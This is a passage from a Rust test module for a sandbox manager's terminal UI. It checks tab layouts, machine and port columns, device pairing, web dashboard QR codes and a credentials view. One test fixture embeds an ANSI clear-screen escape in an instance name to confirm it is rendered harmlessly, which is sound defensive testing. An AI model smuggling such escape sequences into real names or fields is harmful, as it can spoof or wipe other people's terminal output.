        let screen = render(&app, 140, 30);
        assert!(screen.contains("warning: last one"), "unclipped: {screen}");
        assert!(!screen.lines().any(|l| l.contains("browser sandbox: on")), "{screen}");

        let r = &app.snapshot.as_ref().unwrap().instances[0];
        let lines = instance_detail(r, None, None, 138);
        let text = |l: &Line| l.spans.iter().map(|s| s.content.to_string()).collect::<String>();
        let at = |needle: &str| lines.iter().position(|l| text(l) == needle).unwrap();
        assert!(at("identity: host (uid 1000)") > lines.iter().position(|l| text(l).starts_with("drift:")).unwrap());
        assert_eq!(lines[at("warning: one")].spans[0].style, Style::default().fg(Color::Yellow));
        assert_eq!(lines[at("note: three")].spans[0].style, Style::default().add_modifier(Modifier::DIM));
        assert_eq!(lines.len(), 4 + 1 + 6);
    }

    #[test]
    fn notes_wrap_at_spaces_and_cut_past_their_rows() {
        assert_eq!(wrap_note("short", 20, 3), ["short"]);
        assert_eq!(wrap_note("aaa bbb ccc", 7, 3), ["aaa bbb", "  ccc"]);
        assert_eq!(wrap_note("aaaaaaaa", 4, 3), ["aaaa", "  aa", "  aa"]);
        assert_eq!(wrap_note("aaaaaaaaaa", 4, 3), ["aaaa", "  aa", "  a\u{2026}"]);
        assert_eq!(wrap_note("one two three four five", 9, 2), ["one two", "  three\u{2026}"]);
    }

    #[test]
    fn profiles_show_in_the_tree_and_detail() {
        let mut app = phase_app(vec![("web", running(), None), ("old", running(), None), ("bare", running(), None)]);
        let mut s = app.snapshot.clone().unwrap();
        s.instances[0].profile = Some("work".into());
        s.instances[1].profile = Some("personal".into());
        s.instances[1].profile_disallowed = true;
        app.set_snapshot(s);
        app.on_key(KeyEvent::from(KeyCode::Down));
        let screen = render(&app, 140, 30);
        let line = |name: &str| screen.lines().find(|l| l.contains(&format!("  {name} "))).unwrap().to_string();
        assert!(line("web").contains("  web [work] "), "{screen}");
        assert!(line("old").contains("  old [personal] "), "{screen}");
        assert!(!line("bare").contains('['), "{screen}");
        assert!(screen.contains("profile: work"), "{screen}");

        let rows = &app.snapshot.as_ref().unwrap().instances;
        let text = |l: Line| l.spans.iter().map(|s| s.content.to_string()).collect::<String>();
        assert_eq!(profile_detail_line(&rows[1]).map(text).as_deref(), Some("profile: personal (not allowed by the config any more)"));
        assert!(profile_detail_line(&rows[2]).is_none());
        assert_eq!(profile_style(&rows[1]), Style::default().fg(Color::Yellow));
        assert_eq!(profile_style(&rows[0]), Style::default().add_modifier(Modifier::DIM));
    }

    #[test]
    fn identity_notes_show_in_the_header_and_detail() {
        use crate::snapshot::IdentityNote;
        let mut app = phase_app(vec![("web", running(), None)]);
        let mut s = app.snapshot.clone().unwrap();
        s.sandboxes[0].identity = vec![
            IdentityNote { id: "a".into(), text: "sandbox.s: remove remoteUser = \"root\"".into(), acked: true },
            IdentityNote { id: "b".into(), text: "sandbox.s: mounts entry \"x\" -> \"y\"".into(), acked: false },
        ];
        app.set_snapshot(s.clone());
        let screen = render(&app, 140, 30);
        assert!(screen.contains("1 sandbox uses /root (U to update)"), "{screen}");
        let mut asked = phase_app(vec![("web", running(), None)]);
        asked.set_snapshot(s.clone());
        asked.pending_action = Some(crate::tui::prompt::PromptAction::Start { instance: "web".into() });
        assert_eq!(asked.take_pending_action(), None);
        let modal = render(&asked, 140, 30);
        assert!(modal.contains("sandbox s assumes root in the container"), "{modal}");
        assert!(modal.contains("  sandbox.s: mounts entry \"x\" -> \"y\""), "{modal}");
        assert!(!modal.contains("│  sandbox.s: remove remoteUser"), "acked: not listed: {modal}");
        assert!(modal.contains("[u] update  [c] continue as is (don't ask again)  [s] skip this time"), "{modal}");
        assert!(modal.contains("u update · c continue as is · s/esc skip"), "help bar: {modal}");
        assert!(screen.contains("⚠ sandbox.s: remove remoteUser = \"root\""), "{screen}");

        let lines = sandbox_detail(&s, 0, &s.sandboxes[0]);
        assert_eq!(text(lines.last().unwrap()), "⚠ sandbox.s: mounts entry \"x\" -> \"y\"");
        let style = |needle: &str| lines.iter().find(|l| text(l).contains(needle)).unwrap().spans[0].style;
        assert_eq!(style("remoteUser"), Style::default().fg(Color::Yellow).add_modifier(Modifier::DIM));
        assert_eq!(style("mounts entry"), Style::default().fg(Color::Yellow));

        app.on_key(KeyEvent::from(KeyCode::Char('2')));
        let services = render(&app, 140, 30);
        assert!(services.contains("1 sandbox uses /root"), "services view too: {services}");

        s.sandboxes[0].identity[1].acked = true;
        app.set_snapshot(s);
        assert!(!render(&app, 140, 30).contains("uses /root"));
    }

    #[test]
    fn machine_rows_get_a_column_and_unreachable_status() {
        use crate::serve::snapshots::LinkState;
        use crate::tui::remote::tests::sm;
        let mut app = phase_app(vec![("web", running(), None)]);
        let alone = render(&app, 200, 30);
        assert!(!alone.contains("MACHINE"), "{alone}");

        let mut s = app.snapshot.clone().unwrap();
        let mut remote = s.instances[0].clone();
        remote.machine = Some("box".into());
        let mut sandbox = s.sandboxes[0].clone();
        sandbox.machine = Some("box".into());
        s.instances.push(remote);
        s.sandboxes.push(sandbox);
        let mut boxed = sm("box", LinkState::Unreachable);
        boxed.error = Some("Connection refused".into());
        app.machines = vec![boxed, sm("new", LinkState::Connecting)];
        app.set_snapshot(s);
        for _ in 0..3 {
            app.on_key(KeyEvent::from(KeyCode::Down));
        }
        let screen = render(&app, 200, 30);
        let header = screen.lines().find(|l| l.contains("TREE")).unwrap();
        assert!(header.contains("TREE") && header.contains(" MACHINE ") && header.contains("STATUS"), "{screen}");
        let rows: Vec<&str> = screen.lines().filter(|l| l.contains("  web ")).collect();
        assert_eq!(rows.len(), 2, "{screen}");
        assert!(rows[0].contains(" running ") && !rows[0].contains("box"), "local first: {screen}");
        assert!(rows[1].contains(" box ") && rows[1].contains(" unreachable "), "{screen}");
        assert!(screen.contains("box unreachable: Connection refused (last known)"), "{screen}");
        assert!(screen.contains("new: connecting · 1 sandbox"), "{screen}");

        app.machines[0].state = LinkState::Connected;
        let screen = render(&app, 200, 30);
        let rows: Vec<&str> = screen.lines().filter(|l| l.contains("  web ")).collect();
        assert!(rows[1].contains(" running "), "{screen}");
    }

    #[test]
    fn machines_tab_rows() {
        use crate::serve::snapshots::LinkState;
        use crate::tui::remote::tests::sm;
        let mut app = phase_app(vec![("web", running(), None)]);
        let mut down = sm("down", LinkState::Unreachable);
        down.error = Some("Connection refused".into());
        let mut up = sm("box", LinkState::Connected);
        up.agent = true;
        up.version = Some("0.9.1".into());
        down.exposed_by = Some(vec!["control_plane".into(), "box".into(), "down".into()]);
        let g = 1u64 << 30;
        up.capacity = Some(crate::serve::capacity::Capacity {
            runtimes: crate::serve::capacity::Capacity::default().runtimes,
            cpus: Some(8),
            mem_total: Some(32 * g),
            mem_available: Some(14 * g),
            disk_free: Some(120 * g),
            disk_total: Some(500 * g),
            running: 3,
            caps: Some(crate::serve::capacity::Caps { mem: Some(16 * g), ..Default::default() }),
            gpu: None,
        });
        app.set_machines(vec![up, down]);
        app.on_key(KeyEvent::from(KeyCode::Char('5')));
        let screen = render(&app, 180, 30);
        let header = screen.lines().find(|l| l.contains("NAME")).unwrap();
        for col in ["TARGET", "STATE", "AGENT", "VERSION", "CAPACITY"] {
            assert!(header.contains(col), "{screen}");
        }
        assert!(!header.contains("LEND"), "{screen}");
        let line = |name: &str| screen.lines().find(|l| l.contains(&format!("│{name} "))).unwrap().to_string();
        let (up, down) = (line("box"), line("down"));
        assert!(up.contains("me@box") && up.contains(" connected ") && up.contains(" on ") && up.contains("0.9.1"), "{screen}");
        assert!(up.contains("8 cpu · 18/32G · 120G free · 3 run  over cap: mem 18G/16G"), "{screen}");
        assert!(down.contains(" unreachable: Connection refused ") && down.contains(" off ") && down.contains(" - "), "{screen}");
        assert!(down.contains("│down  exposed via box ") && !up.contains("exposed"), "{screen}");
        assert!(down.trim_end_matches('│').trim_end().ends_with("-            -"), "{down}");
        assert!(screen.find("│box ").unwrap() < screen.find("│down ").unwrap(), "{screen}");
        assert!(screen.contains("Machines"), "{screen}");
    }

    #[test]
    fn remote_forwards_get_a_machine_column() {
        let row = |id: u64, target: &str, machine: Option<&str>| PortRow {
            id,
            local: format!("127.0.0.1:{}", 8080 + id),
            target: target.into(),
            process: None,
            state: "active".into(),
            conns: 0,
            configured: false,
            open: false,
            machine: machine.map(String::from),
        };
        let mut app = phase_app(vec![("web", running(), None)]);
        app.tab = Tab::Ports;
        app.set_ports(vec![row(0, "web:3000", None)]);
        let alone = render(&app, 160, 20);
        assert!(alone.contains("LOCAL") && !alone.contains("MACHINE"), "{alone}");

        app.set_ports(vec![row(0, "web:3000", None), row(1, "box/api:3000", Some("box"))]);
        let screen = render(&app, 160, 20);
        let header = screen.lines().find(|l| l.contains("LOCAL")).unwrap();
        assert!(header.contains(" MACHINE ") && header.contains("TARGET"), "{screen}");
        let local = screen.lines().find(|l| l.contains("127.0.0.1:8080")).unwrap();
        assert!(local.contains(" web:3000") && !local.contains("box"), "{screen}");
        let remote = screen.lines().find(|l| l.contains("127.0.0.1:8081")).unwrap();
        assert!(remote.contains(" box ") && remote.contains(" api:3000") && !remote.contains("box/"), "{screen}");
    }

    #[test]
    fn the_web_ui_tab_lists_requests_then_devices_and_the_bar_counts_requests() {
        use crate::serve::api::{PairingRequest, WebDevice};
        let mut app = phase_app(vec![("web", running(), None)]);
        app.tab = Tab::WebUi;
        let empty = render(&app, 160, 20);
        assert!(empty.contains("No paired devices. Open the web dashboard in a browser"), "{empty}");

        let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs();
        app.set_web_devices(vec![WebDevice { id: "D-1".into(), name: "Mac · Firefox".into(), paired: now - 3 * 3600, last_seen: now - 120, host_terminals: false }]);
        app.set_pairings(vec![PairingRequest { id: "P-1".into(), name: "iPhone · Safari".into(), address: "10.0.0.2".into(), age: 5 }]);
        assert!(matches!(app.modal, Modal::None), "a request opens nothing by itself");
        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Enter));
        let with_modal = render(&app, 160, 20);
        assert!(with_modal.contains("Pair a device") && with_modal.contains("iPhone · Safari (10.0.0.2) asks to use the web dashboard."), "{with_modal}");
        assert!(with_modal.contains("___ ___") && with_modal.contains("Type the code it shows."), "{with_modal}");
        app.modal = Modal::None;
        let screen = render(&app, 160, 20);
        let request = screen.lines().find(|l| l.contains("iPhone · Safari")).unwrap();
        assert!(request.contains("10.0.0.2") && request.contains("asking to pair") && request.contains("opened now"), "{screen}");
        let device = screen.lines().find(|l| l.contains("Mac · Firefox")).unwrap();
        assert!(device.contains("D-1") && device.contains(" 3h ") && device.contains(" 2m"), "{screen}");
        assert!(screen.find("iPhone").unwrap() < screen.find("Mac · Firefox").unwrap(), "{screen}");
        let bar = screen.lines().next().unwrap();
        assert!(bar.contains("Web UI") && !bar.contains("asking to pair"), "the bar counts the Inbox's threads: {bar}");
        let put = crate::inbox::AskPut {
            key: "P-1".into(),
            owner: crate::inbox::HOST_OWNER.into(),
            owner_name: "devsandbox".into(),
            title: "A device wants into devsandbox web: iPhone · Safari".into(),
            message: Vec::new(),
            ask: crate::inbox::HostAsk::Pairing,
        };
        let mut inbox = crate::inbox::Inbox::default();
        inbox.ask_sync(crate::inbox::ask::Source::Pairing, now, &[put], &|_| crate::inbox::AskEnd::Expired);
        app.set_inbox(inbox);
        let bar = render(&app, 160, 20).lines().next().unwrap().to_string();
        assert!(bar.contains("1 device asking to pair (Inbox)"), "{bar}");
    }

    #[test]
    fn the_credentials_tab_draws_its_tree_its_detail_and_why_it_is_empty() {
        use crate::commands::access::{Credential, Expires, SecretRow, Token, Use, VersionRow};
        let mut app = phase_app(vec![("web", running(), None)]);
        app.tab = Tab::Credentials;
        assert!(render(&app, 160, 24).contains("loading…"));
        app.set_credentials(Err("credentials: needs devsandbox serve (connection lost)".into()));
        let down = render(&app, 160, 24);
        assert!(down.contains("credentials: needs devsandbox serve (connection lost)"), "{down}");

        let version = "0123456789abcdef0123456789abcdef".to_string();
        let secret = SecretRow {
            key: "gh".into(),
            profile: None,
            reach: None,
            untracked: false,
            token: Token::Static,
            broken: None,
            expires: Some(Expires { at: 1_900_000_000, days: 3, expired: false, warn: true }),
            instances: vec![
                Use { instance: "api".into(), version: version.clone(), approved: true, unknown: None },
                Use { instance: "web-1\u{1b}[2J".into(), version: version.clone(), approved: true, unknown: None },
            ],
            answers: Vec::new(),
        };
        let gh = Credential {
            name: "gh".into(),
            kind: "github".into(),
            source: "file".into(),
            profiles: None,
            max: None,
            members: Vec::new(),
            approvers: Vec::new(),
            delegate: Vec::new(),
            as_: Vec::new(),
            broad: false,
            orgs: Vec::new(),
            org_fence: false,
            approved: vec![VersionRow { version, latest: true, unused: false }],
            pending: Vec::new(),
            rules: Vec::new(),
            secrets: vec![secret],
        };
        app.set_credentials(Ok(vec![gh]));
        let screen = render(&app, 160, 24);
        let row = screen.lines().find(|l| l.contains("▸ gh")).unwrap_or_else(|| panic!("{screen}"));
        assert!(row.contains(" github ") && row.contains(" file ") && row.contains(" static ") && row.contains(" in 3 days "), "{row}");
        assert!(screen.contains("credential  gh: github, source file"), "{screen}");
        assert!(screen.contains("approved    0123456789ab (latest) · api, web-1[2J"), "plain text: {screen}");
        let header = screen.lines().find(|l| l.contains("KIND")).unwrap_or_else(|| panic!("{screen}"));
        assert!(header.contains("NAME") && !header.contains("TREE"), "{header}");
        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Right));
        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Down));
        let buf = draw_buffer(&app, 160, 24);
        let rows = rows_of(&buf);
        let (x, y) = find_cell(&rows, "in 3 days");
        assert_eq!(buf[(x, y)].fg, Color::Yellow, "within the warn window, on the unselected credential row");
        let name = buf[find_cell(&rows, "▾ gh")].style();
        assert_eq!((name.fg, name.add_modifier.contains(Modifier::BOLD)), (Some(ACCENT), true), "as a sandbox row");
        assert!(buf[find_cell(&rows, "shared ")].style().add_modifier.contains(Modifier::ITALIC));
        let instance = |n: &str| {
            let y = rows.iter().position(|r| r.contains(&format!("{n} ")) && r.contains("approved")).unwrap_or_else(|| panic!("{n}:\n{}", rows.join("\n")));
            let x = |s: &str| rows[y][..rows[y].find(s).unwrap()].chars().count() as u16;
            (x(n), x("0123456789ab"), y as u16)
        };
        let ((name_a, version_a, ya), (name_b, version_b, yb)) = (instance("api"), instance("web-1[2J"));
        assert_eq!((name_a, version_a), (name_b, version_b), "the instances in one column, their versions in another");
        assert_eq!(name_a, find_cell(&rows, "secret").0 + "instances  ".len() as u16, "under the values");
        assert_eq!((buf[(name_a, ya)].fg, buf[(name_b, yb)].fg), (Color::Cyan, Color::Cyan));
        assert!(buf[(name_a, ya)].style().add_modifier.contains(Modifier::BOLD));
        let approved = rows[ya as usize].rfind("approved").unwrap();
        assert_eq!(buf[(rows[ya as usize][..approved].chars().count() as u16, ya)].fg, Color::Green, "approved as the cli paints it");
        assert!(buf[find_cell(&rows, "file ")].style().add_modifier.contains(Modifier::DIM), "SOURCE dim");
        let profile = shade_style(Shade::Profile);
        assert_eq!((profile.fg, profile.add_modifier.contains(Modifier::BOLD)), (Some(Color::Cyan), false), "a profile never looks like a bold cyan instance name");
        assert_eq!(shade_style(Shade::Ok).fg, Some(Color::Green));
        assert!(render(&app, 160, 24).contains("  shared "), "expanded into its secret");
        assert!(screen.lines().next().unwrap().contains("Credentials"), "{screen}");
        assert!(screen.lines().last().unwrap().contains("d revoke (rule, kept answer)"), "{screen}");
    }

    #[test]
    fn the_web_panel_fits_its_text_and_the_qr_hint() {
        let lines = vec!["running · S stops it".to_string(), "http://192.168.1.23:7690/  your network, plain HTTP".to_string()];
        assert_eq!(web_panel_height(Rect::new(0, 0, 120, 40), &lines, true), 5);
        assert_eq!(web_panel_height(Rect::new(0, 0, 120, 40), &lines, false), 4);
        assert_eq!(web_panel_height(Rect::new(0, 0, 32, 40), &lines, false), 5, "a wrapped line counts");
        assert_eq!(web_panel_height(Rect::new(0, 0, 120, 3), &lines, true), 3, "never past the area");
    }

    #[test]
    fn a_wrapped_link_is_clickable_on_every_row_it_takes() {
        use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
        let url = "http://192.168.1.23:7690/";
        let area = Rect::new(0, 0, 10, 6);
        let mut buf = ratatui::buffer::Buffer::empty(area);
        let line = Line::from(vec![link_span(url), Span::raw("  this machine")]);
        let text = Paragraph::new(vec![Line::from("running"), line]).wrap(Wrap { trim: false });
        ratatui::widgets::Widget::render(text, area, &mut buf);
        let mut app = App::new(PathBuf::from("/tmp"));
        record_links(&app, &buf, area, &[url.to_string()]);
        let mut click = |x: u16, y: u16| {
            for kind in [MouseEventKind::Down(MouseButton::Left), MouseEventKind::Up(MouseButton::Left)] {
                app.on_mouse(&MouseEvent { kind, column: x, row: y, modifiers: KeyModifiers::NONE }, area);
            }
            app.take_pending_link()
        };
        for (x, y) in [(0, 1), (9, 2), (4, 3)] {
            assert_eq!(click(x, y).as_deref(), Some(url), "({x}, {y})");
        }
        assert_eq!(click(5, 3), None, "past its last character");
        assert_eq!(click(0, 0), None);
    }

    #[test]
    fn the_tailnet_nodes_login_link_is_clickable_and_its_states_are_styled() {
        use crate::serve::api::{WebReachChoice, WebStatus};
        use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
        let login = "https://login.tailscale.com/a/1f2e3d";
        let status = |enabled: bool, reach: &str, why: &str| WebStatus {
            enabled,
            running: enabled,
            pid: None,
            port: 7690,
            reaches: vec![reach.into()],
            choices: vec![
                WebReachChoice { reach: "local".into(), on: false, available: true, why: None, address: Some("http://127.0.0.1:7690/".into()) },
                WebReachChoice { reach: "network".into(), on: reach == "network", available: true, why: None, address: Some("http://192.168.1.23:7690/".into()) },
                WebReachChoice {
                    reach: "tailscale".into(),
                    on: reach == "tailscale",
                    available: why != crate::serve::web::CERTS_OFF,
                    why: Some(why.into()),
                    address: None,
                },
            ],
            urls: vec!["http://127.0.0.1:7690/".into()],
            error: None,
            restarts: 0,
        };
        let mut app = phase_app(vec![("web", running(), None)]);
        app.tab = Tab::WebUi;
        app.set_web_server(Some(status(true, "tailscale", &format!("log in at {login}"))), true);
        let buf = draw_buffer(&app, 160, 40);
        let (x, y) = find_cell(&rows_of(&buf), &format!("{login}  log in to add this machine's dashboard node to your tailnet"));
        let underlined = |x: u16| buf[(x, y)].modifier.contains(Modifier::UNDERLINED);
        assert!((x..x + login.len() as u16).all(underlined), "the login url is a link");
        assert!(!(x + login.len() as u16..x + login.len() as u16 + 10).any(underlined), "its note isn't");
        let area = Rect::new(0, 0, 160, 40);
        for kind in [MouseEventKind::Down(MouseButton::Left), MouseEventKind::Up(MouseButton::Left)] {
            app.on_mouse(&MouseEvent { kind, column: x + 4, row: y, modifiers: KeyModifiers::NONE }, area);
        }
        assert_eq!(app.take_pending_link().as_deref(), Some(login));

        app.set_web_server(Some(status(true, "tailscale", crate::serve::web::CONNECTING)), true);
        let buf = draw_buffer(&app, 160, 40);
        let (x, y) = find_cell(&rows_of(&buf), crate::serve::web::CONNECTING);
        assert!(buf[(x, y)].modifier.contains(Modifier::DIM), "connecting is a note");
        app.set_web_server(Some(status(true, "tailscale", crate::serve::web::CERTS_OFF)), true);
        let buf = draw_buffer(&app, 160, 40);
        let (x, y) = find_cell(&rows_of(&buf), "HTTPS certificates are off");
        assert_eq!(buf[(x, y)].fg, Color::Yellow, "certificates off is a warning");

        app.set_web_server(Some(status(false, "network", &format!("log in at {login}"))), true);
        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Char('s')));
        let buf = draw_buffer(&app, 160, 40);
        let rows = rows_of(&buf);
        let (x, y) = find_cell(&rows, "tailscale  no address now");
        assert_eq!(buf[(x, y)].fg, Color::Yellow, "an available choice reads as one");
        assert!(!buf[(x, y)].modifier.contains(Modifier::DIM));
        let (x, y) = find_cell(&rows, &format!("log in at {login}"));
        assert!(buf[(x, y)].modifier.contains(Modifier::DIM), "its why is a dimmed hint");
        app.modal = Modal::None;

        let tailnet = "https://devsandbox-mac.tail1.ts.net/";
        let mut both = status(true, "network", "");
        both.reaches = vec!["network".into(), "tailscale".into()];
        both.choices[2] = WebReachChoice { reach: "tailscale".into(), on: true, available: true, why: None, address: Some(tailnet.into()) };
        both.urls = vec!["http://192.168.1.23:7690/".into(), tailnet.into()];
        app.set_web_server(Some(both), true);
        let buf = draw_buffer(&app, 160, 40);
        let rows = rows_of(&buf);
        let (_, net_y) = find_cell(&rows, "http://192.168.1.23:7690/  your network, plain HTTP");
        let (x, y) = find_cell(&rows, &format!("{tailnet}  tailscale"));
        assert_eq!(y, net_y + 1, "every reach on, listed");
        assert!((x..x + tailnet.len() as u16).all(|x| buf[(x, y)].modifier.contains(Modifier::UNDERLINED)), "the tailnet address is a link");
        assert!(rows.iter().any(|r| r.contains("c shows the QR code")));
        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Char('c')));
        assert!(matches!(&app.modal, Modal::Qr(url) if url == tailnet), "the QR code prefers the tailnet");
    }

    #[test]
    fn an_address_wrapped_to_a_row_start_in_the_state_line_is_no_link() {
        use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
        let url = "http://192.168.1.23:7690/";
        let area = Rect::new(0, 0, 30, 6);
        let mut buf = ratatui::buffer::Buffer::empty(area);
        let state = Line::from(format!("restarting (2), cannot bind {url} · S stops it"));
        let line = Line::from(vec![link_span(url), Span::raw("  network")]);
        let text = Paragraph::new(vec![state, line]).wrap(Wrap { trim: false });
        ratatui::widgets::Widget::render(text, area, &mut buf);
        assert_eq!(buf[(0, 1)].symbol(), "h", "the error's address starts row 1");
        let mut app = App::new(PathBuf::from("/tmp"));
        record_links(&app, &buf, area, &[url.to_string()]);
        let mut click = |x: u16, y: u16| {
            for kind in [MouseEventKind::Down(MouseButton::Left), MouseEventKind::Up(MouseButton::Left)] {
                app.on_mouse(&MouseEvent { kind, column: x, row: y, modifiers: KeyModifiers::NONE }, area);
            }
            app.take_pending_link()
        };
        assert_eq!(click(0, 1), None);
        let y = (2..6).find(|&y| buf[(0, y)].symbol() == "h").unwrap();
        assert_eq!(click(0, y).as_deref(), Some(url));
    }

    #[test]
    fn the_web_ui_tab_shows_the_web_server_and_its_qr_code() {
        use crate::serve::api::{WebReachChoice, WebStatus};
        let mut app = phase_app(vec![("web", running(), None)]);
        app.tab = Tab::WebUi;
        let choice = |reach: &str, address: Option<&str>, why: Option<&str>| WebReachChoice {
            reach: reach.into(),
            on: reach == "network",
            available: why.is_none(),
            why: why.map(String::from),
            address: address.map(String::from),
        };
        let status = |enabled: bool, running: bool| WebStatus {
            enabled,
            running,
            pid: None,
            port: 7690,
            reaches: vec!["network".into()],
            choices: vec![
                choice("local", Some("http://127.0.0.1:7690/"), None),
                choice("network", Some("http://192.168.1.23:7690/"), None),
                choice("tailscale", None, Some(crate::serve::web::CERTS_OFF)),
            ],
            urls: vec!["http://127.0.0.1:7690/".into(), "http://192.168.1.23:7690/".into()],
            error: None,
            restarts: 0,
        };
        app.set_web_server(Some(status(false, false)), false);
        let off = render(&app, 160, 40);
        assert!(off.contains("Web dashboard") && off.contains("off · s starts the web dashboard on http://192.168.1.23:7690/"), "{off}");
        assert!(!off.contains('▀') && !off.contains("serve install") && !off.contains("c shows the QR code"), "{off}");
        assert!(off.find("off · s starts").unwrap() < off.find("No paired devices").unwrap(), "{off}");
        let buf = draw_buffer(&app, 160, 40);
        let (x, y) = find_cell(&rows_of(&buf), "http://192.168.1.23:7690/ (plain");
        assert!(!buf[(x, y)].modifier.contains(Modifier::UNDERLINED), "an off server's address is no link");
        assert!(off.contains("s start web · e web reach · S stop web"), "{off}");
        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Char('s')));
        let picker = render(&app, 160, 40);
        assert!(picker.contains("Start the web dashboard, reached from:"), "{picker}");
        assert!(picker.contains("  [ ] local      http://127.0.0.1:7690/"), "{picker}");
        assert!(picker.contains("› [x] network    http://192.168.1.23:7690/"), "{picker}");
        assert!(picker.contains(&format!("[ ] tailscale  no address now · {}", crate::serve::web::CERTS_OFF)), "{picker}");
        assert!(picker.contains("[space] on/off  [enter] apply  [esc] cancel"), "{picker}");
        assert!(picker.contains("↑↓ move · space on/off · enter apply · esc cancel"), "{picker}");
        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Up));
        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Char(' ')));
        let toggled = render(&app, 160, 40);
        assert!(toggled.contains("› [x] local      http://127.0.0.1:7690/"), "{toggled}");
        app.modal = Modal::None;

        app.set_web_server(Some(status(true, true)), false);
        let on = render(&app, 160, 40);
        assert!(!on.contains('▀') && on.contains("c shows the QR code"), "the panel never draws the code: {on}");
        assert!(on.contains("`devsandbox serve install` keeps it running"), "{on}");
        assert!(on.lines().next().unwrap().contains("Web UI"), "{on}");
        let buf = draw_buffer(&app, 160, 40);
        let (x, y) = find_cell(&rows_of(&buf), "http://192.168.1.23:7690/  your network");
        let underlined = |x: u16, y: u16| buf[(x, y)].modifier.contains(Modifier::UNDERLINED);
        assert!((x..x + 25).all(|x| underlined(x, y)), "the address is a link");
        assert!(!(x + 25..x + 40).any(|x| underlined(x, y)), "its label isn't");

        let small = render(&app, 80, 24);
        assert!(!small.contains('▀') && small.contains("c shows the QR code"), "{small}");

        app.on_key(crossterm::event::KeyEvent::from(crossterm::event::KeyCode::Char('c')));
        let modal = render(&app, 80, 24);
        let (_, top, w, h) = qr_box(&draw_buffer(&app, 80, 24)).unwrap();
        assert_eq!((w, h), (29, 15), "{modal}");
        let url = modal.lines().position(|l| l.contains("http://192.168.1.23:7690/") && !l.contains("your network")).unwrap();
        assert_eq!(url as u16, top + h, "the url under the code: {modal}");
        let buf = draw_buffer(&app, 80, 24);
        let (x, y) = find_cell(&rows_of(&buf), "http://192.168.1.23:7690/");
        assert!((x..x + 25).all(|x| buf[(x, y)].modifier.contains(Modifier::UNDERLINED)), "{modal}");
        assert!(modal.contains("esc/q/enter close"), "{modal}");
        let tiny = render(&app, 40, 12);
        assert!(qr_box(&draw_buffer(&app, 40, 12)).is_none() && tiny.contains("enlarge the terminal for the QR code"), "{tiny}");

        app.set_cell_aspect(Some(2.4));
        let (_, _, w, h) = qr_box(&draw_buffer(&app, 160, 60)).unwrap();
        assert_eq!((w, h), (73, 29), "5×2 sub-pixel modules");
        assert!(qr_box(&draw_buffer(&app, 40, 12)).is_none());
        app.set_cell_aspect(None);
        app.modal = Modal::None;

        let mut unserved = status(true, true);
        unserved.urls.truncate(1);
        unserved.reaches = vec!["local".into()];
        unserved.choices[0].on = true;
        unserved.choices[1].on = false;
        unserved.error = Some("the Tailscale sidecar exited: exit 1".into());
        app.set_web_server(Some(unserved), true);
        let buf = draw_buffer(&app, 160, 40);
        let (x, y) = find_cell(&rows_of(&buf), "last error: the Tailscale sidecar exited: exit 1");
        let (_, url_y) = find_cell(&rows_of(&buf), "http://127.0.0.1:7690/  this machine");
        assert_eq!(y, url_y + 1, "right under the addresses");
        assert_eq!(buf[(x, y)].fg, Color::Yellow);

        app.web_server_lost();
        let lost = render(&app, 160, 40);
        assert!(!lost.contains("Web dashboard"), "{lost}");
    }

    #[test]
    fn the_pairing_field_groups_its_digits_by_three() {
        assert_eq!(pairing_field(""), "___ ___");
        assert_eq!(pairing_field("4829"), "482 9__");
        assert_eq!(pairing_field("482913"), "482 913");
    }

    fn running() -> ContainerStatus {
        ContainerStatus::Running("Up".into())
    }

    fn inbox_app() -> App {
        let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs();
        let mut a = dthread("#6900 feat/agent-run-cost", State::NeedsYou, Some("review draft replies"));
        a.updated_at = now - 120;
        a.unread = true;
        a.link = Some("https://example.com/pr/6900".into());
        let mut b = dthread("#7414 fix/login", State::Active, Some("running ci"));
        b.updated_at = now - 3600;
        let c = note("ci failed on main", Level::Warn, now - 3 * 86_400);
        let mut d = dthread("#7001 docs/config", State::Done, None);
        d.updated_at = now - 5 * 86_400;
        let e = note("image rebuilt", Level::Info, now - 6 * 86_400);
        let mut threads = vec![a, b, c, d, e];
        for (i, t) in threads.iter_mut().enumerate() {
            t.id = i as u64 + 1;
            t.owner = format!("{}-id", t.owner_name);
        }
        let mut inbox = Inbox::default();
        inbox.threads = threads;
        let mut app = App::new(PathBuf::from("/tmp"));
        app.set_inbox(inbox);
        app.on_key(KeyEvent::from(KeyCode::Char('4')));
        for _ in 0..3 {
            app.on_key(KeyEvent::from(KeyCode::Right));
        }
        app
    }

    #[test]
    fn inbox_renders_cards() {
        let app = inbox_app();
        let screen = render(&app, 120, 30);
        if std::env::var_os("SHOW_INBOX").is_some() {
            println!("{screen}");
        }
        assert!(screen.contains("‹ Needs you 1 │ Active 1 │ Done 1 │ All 5 ›"), "{screen}");
        assert!(screen.contains("╭ Inbox "), "{screen}");
        assert!(screen.contains("▌#7001 docs/config"), "{screen}");
        assert!(screen.contains(" #6900 feat/agent-run-cost ↗"), "{screen}");
        assert!(screen.contains("▲ warn"), "{screen}");
    }

    #[test]
    fn tab_spans_match_the_rendered_tab_line() {
        let app = inbox_app();
        assert_eq!(app.tab_title(Tab::Inbox), "Inbox (1)");
        let screen = render(&app, 120, 30);
        let first: Vec<char> = screen.lines().next().unwrap().chars().collect();
        let frame = Rect::new(0, 0, 120, 30);
        let spans = tab_spans(&app);
        for (tab, title, r) in &spans {
            let drawn: String = first[r.start as usize..r.end as usize].iter().collect();
            assert_eq!(drawn, format!(" {title} "));
            assert_eq!(tab_hit(&app, frame, r.start, 0), Some(*tab));
            assert_eq!(tab_hit(&app, frame, r.end - 1, 0), Some(*tab));
            assert_eq!(tab_hit(&app, frame, r.start, 1), None);
        }
        for w in spans.windows(2) {
